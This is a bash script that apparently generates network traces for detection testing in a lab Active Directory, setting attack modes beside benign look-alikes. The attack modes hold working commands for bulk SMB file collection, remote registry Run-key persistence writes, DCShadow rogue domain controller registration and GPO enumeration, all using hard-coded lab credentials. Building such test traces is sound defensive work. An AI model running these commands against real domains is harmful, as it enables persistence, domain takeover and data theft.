#!/bin/bash
# Group G1 (attack-us26-b3) domain client driver. One MODE = one trace. Best-effort: against a Samba
# DC some requests are refused; the CLIENT REQUEST on the wire is the detection marker, so we log the
# server reply and still exit 0. Unknown MODE exits 2.
HOST="${1:-victim}"; MODE="${2:-smb-collection}"
DC_IP=203.0.113.100
DC_HOST=dc.lab.test
REALM=LAB.TEST
ADMIN='Administrator'
PASS='Passw0rd!Lab123'
BASE='DC=lab,DC=test'
grep -q "$DC_HOST" /etc/hosts || echo "$DC_IP $DC_HOST dc" >> /etc/hosts

imp(){ n="$1"; shift; if command -v "impacket-$n" >/dev/null 2>&1; then "impacket-$n" "$@"; elif command -v "$n.py" >/dev/null 2>&1; then "$n.py" "$@"; else echo "UNAVAILABLE impacket-$n"; return 127; fi; }

echo "[gen] waiting for DC $DC_IP (LDAP 389 + SMB 445)"
for i in $(seq 1 90); do
  if timeout 2 bash -c ": </dev/tcp/$DC_IP/445" 2>/dev/null && timeout 2 bash -c ": </dev/tcp/$DC_IP/389" 2>/dev/null; then echo "[gen] DC reachable after ${i}s"; break; fi
  sleep 2
done
sleep 3   # let tcpdump settle and samba finish opening all services

run(){ echo "+ $*"; "$@" 2>&1 | sed 's/^/  /'; echo "  (rc=${PIPESTATUS[0]})"; }

case "$MODE" in
  smb-collection)
    echo "### T1039 Data from Network Shared Drive (SMB): map a share and download files of interest (net use + recursive get)"
    echo "-- enumerate the share (net view / net use equivalent):"
    run smbclient "//$DC_IP/data" -U "$REALM\\$ADMIN%$PASS" -c 'ls'
    echo "-- recursively pull every file of interest (collection):"
    run smbclient "//$DC_IP/data" -U "$REALM\\$ADMIN%$PASS" -c 'prompt OFF; recurse ON; lcd /tmp; mget *'
    echo "-- files collected locally:"; ls -l /tmp/*.xlsx /tmp/*.csv /tmp/*.txt /tmp/*.docx 2>/dev/null | sed 's/^/  /'
    ;;
  smb-collection-benign)
    echo "### Benign SMB file access on the same share: a single expected file read (normal file copy)"
    run smbclient "//$DC_IP/data" -U "$REALM\\$ADMIN%$PASS" -c 'lcd /tmp; get report.docx'
    ;;
  winreg-modify)
    echo "### T1112 Modify Registry (WINREG/MS-RRP): remote registry writes (reg add equivalent)"
    echo "-- impacket reg add (real tool; against Samba it OpenKeys then the path is absent):"
    run imp reg "$REALM/$ADMIN:$PASS@$DC_IP" add -keyName 'HKLM\Software\Microsoft\Windows\CurrentVersion\Run' -v Updater -vt REG_SZ -vd 'C:\Windows\Temp\u.exe'
    echo "-- force the write markers (impacket rrp: CreateKey opnum 6 + SetValue opnum 22):"
    run /opt/venv/bin/python3 /lab/winreg_modify.py "$DC_IP" "$REALM" "$ADMIN" "$PASS"
    ;;
  winreg-query)
    echo "### Benign WINREG read: remote registry query via impacket reg (reg query equivalent, read only)"
    run imp reg "$REALM/$ADMIN:$PASS@$DC_IP" query -keyName 'HKLM\Software\Microsoft\Windows NT\CurrentVersion'
    run imp reg "$REALM/$ADMIN:$PASS@$DC_IP" query -keyName 'HKLM\System\CurrentControlSet\Control'
    ;;
  dcshadow)
    echo "### T1207 Rogue Domain Controller (DCShadow, DCERPC/MS-DRSR) reimplementation of mimikatz lsadump::dcshadow wire markers"
    echo "-- (1) register a rogue nTDSDSA/server object in the Configuration NC via LDAP add (rogue DC registration):"
    run ldapadd -x -H "ldap://$DC_IP" -D "$ADMIN@$REALM" -w "$PASS" -f /lab/dcshadow.ldif
    echo "-- (2) DRSUAPI bind + IDL_DRSReplicaAdd (opnum 5): force the legit DC to pull the injected changes:"
    run /opt/venv/bin/python3 /lab/drsuapi_dcshadow.py "$DC_IP" "$REALM" "$ADMIN" "$PASS"
    ;;
  gpo-discovery)
    echo "### T1615 Group Policy Discovery (reimplementation of Get-GPO/gpresult wire behaviour: LDAP groupPolicyContainer + SYSVOL gpt.ini)"
    echo "-- LDAP query for all Group Policy objects (objectClass=groupPolicyContainer):"
    run ldapsearch -x -H "ldap://$DC_IP" -D "$ADMIN@$REALM" -w "$PASS" -b "CN=Policies,CN=System,$BASE" '(objectClass=groupPolicyContainer)' cn displayName gPCFileSysPath
    echo "-- read the Default Domain Policy template from SYSVOL (gpt.ini):"
    run smbclient "//$DC_IP/sysvol" -U "$REALM\\$ADMIN%$PASS" -c 'cd lab.test\Policies\{31B2F340-016D-11D2-945F-00C04FB984F9}; ls; get GPT.INI /tmp/gpt.ini'
    echo "-- gpt.ini contents:"; cat /tmp/gpt.ini 2>/dev/null | sed 's/^/  /'
    ;;
  benign)
    echo "### Benign domain activity: Kerberos logon, SMB listing + file read/write, LDAP user lookup, samba-tool query"
    echo "$PASS" | kinit "$ADMIN@$REALM" 2>&1 | sed 's/^/  /' || true
    run klist
    run smbclient "//$DC_IP/sysvol" -U "$REALM\\$ADMIN%$PASS" -c 'ls'
    printf 'hello lab %s\n' "$(date)" > /tmp/hello.txt
    run smbclient "//$DC_IP/sysvol" -U "$REALM\\$ADMIN%$PASS" -c 'cd lab.test; put /tmp/hello.txt hello.txt; get hello.txt /tmp/back.txt; ls'
    run ldapsearch -x -H "ldap://$DC_IP" -D "$ADMIN@$REALM" -w "$PASS" -b "CN=Users,$BASE" '(sAMAccountName=labuser)' cn sAMAccountName userPrincipalName
    samba-tool user list -U "$ADMIN%$PASS" -H "ldap://$DC_IP" 2>&1 | sed 's/^/  /' || true
    ;;
  smb-files-benign)
    echo "### mmt-G1 extra benign: ordinary use of the share, three single-file copies in one session (below the 4-file collection threshold)"
    run smbclient "//$DC_IP/data" -U "$REALM\\$ADMIN%$PASS" -c 'ls; lcd /tmp; get passwords.txt; get clients.csv; cd reports; ls; get report.docx'
    ;;
  gpo-objcat)
    echo "### mmt-G1 extra attack variant: PowerView Get-DomainGPO style LDAP search (objectCategory=groupPolicyContainer), subtree from the domain root"
    run ldapsearch -x -H "ldap://$DC_IP" -D "$ADMIN@$REALM" -w "$PASS" -b "$BASE" -s sub '(objectCategory=groupPolicyContainer)' displayName gPCFileSysPath
    ;;
  gpo-base-benign)
    echo "### mmt-G1 extra benign look-alike: base-scope reads of the two default GPO objects by DN (one object per search, no enumeration)"
    run ldapsearch -x -H "ldap://$DC_IP" -D "$ADMIN@$REALM" -w "$PASS" -s base -b "CN={31B2F340-016D-11D2-945F-00C04FB984F9},CN=Policies,CN=System,$BASE" '(objectClass=*)' gPCFileSysPath versionNumber
    run ldapsearch -x -H "ldap://$DC_IP" -D "$ADMIN@$REALM" -w "$PASS" -s base -b "CN={6AC1786C-016F-11D2-945F-00C04FB984F9},CN=Policies,CN=System,$BASE" '(objectClass=groupPolicyContainer)' gPCFileSysPath versionNumber
    ;;
  winreg-net-setvalue)
    echo "### mmt-G1 extra attack variant: Samba net rpc registry (real tool) remote CreateKey + SetValue over the winreg pipe"
    run net rpc registry createkey 'HKLM\Software\Microsoft\Windows\CurrentVersion\Run\Upd' -I "$DC_IP" -U "$REALM\\$ADMIN%$PASS"
    run net rpc registry setvalue 'HKLM\Software\Microsoft\Windows\CurrentVersion\Run' Updater sz 'C:\Windows\Temp\u.exe' -I "$DC_IP" -U "$REALM\\$ADMIN%$PASS"
    ;;
  *) echo "Error: mode '$MODE' has no branch. Add one for the new trace." >&2; exit 2;;
esac
echo "[gen] mode $MODE complete"
exit 0
